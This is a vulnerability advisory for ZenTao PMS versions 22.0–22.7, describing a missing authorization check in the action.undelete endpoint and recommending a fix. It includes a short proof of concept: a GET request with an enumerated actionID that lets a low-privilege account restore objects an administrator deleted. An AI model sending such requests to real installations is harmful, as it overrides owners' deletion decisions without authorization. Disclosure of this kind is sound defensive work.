# ZTA-2026-004 — ZenTao PMS Arbitrary Restore of Deleted Objects (action.undelete)

| | |
|---|---|
| **Product** | ZenTao Project Management System (open source) |
| **Vendor** | Easycorp / Qingdao Easysoft |
| **Affected versions** | 22.0 through 22.7 (verified on 22.7) |
| **Component** | `module/action/control.php` → `undelete()` |
| **Class** | Missing Authorization (CWE-862), IDOR (CWE-639) |
| **CVSS 3.1** | `AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N` = **6.5 Medium** |
| **CNVD** | CNVD-C-2026-1095017 |

## Summary

`action::undelete` (`/index.php?m=action&f=undelete&actionID=N`) validates only that the action record exists — **not the caller's identity or object ownership**. Any standard-role account can restore objects deliberately deleted by administrators or owners (products, projects, documents, tasks…) by enumerating sequential `actionID` values. The trash interface itself lists deletion records to regular users, effectively providing a ready-made target list.

This defeats deliberate deletion decisions: attackers can resurrect sensitive documents, malicious content or purged objects, and can persistently undo administrative deletions — the "delete" operation loses its protective meaning.

## Proof of Concept

```
# SETUP: admin deletes an acl=private product via API
# zt_product: id=1 deleted=1
# zt_action:  id=62 objectType=product objectID=1 actor=admin action=deleted

# ATTACK: low-privilege account (no access to the product) restores it
GET /index.php?m=action&f=undelete&actionID=62
→ success (reload)

# AFTER: zt_product: id=1 deleted=0  — admin's deletion reversed by lowpriv
```

## Fix Recommendation

Validate the caller's delete/manage permission on the target object before restoring; consider restricting `action.trash/undelete` privileges to administrative roles.

## Credit

WhiteSRC — 2026-12-01
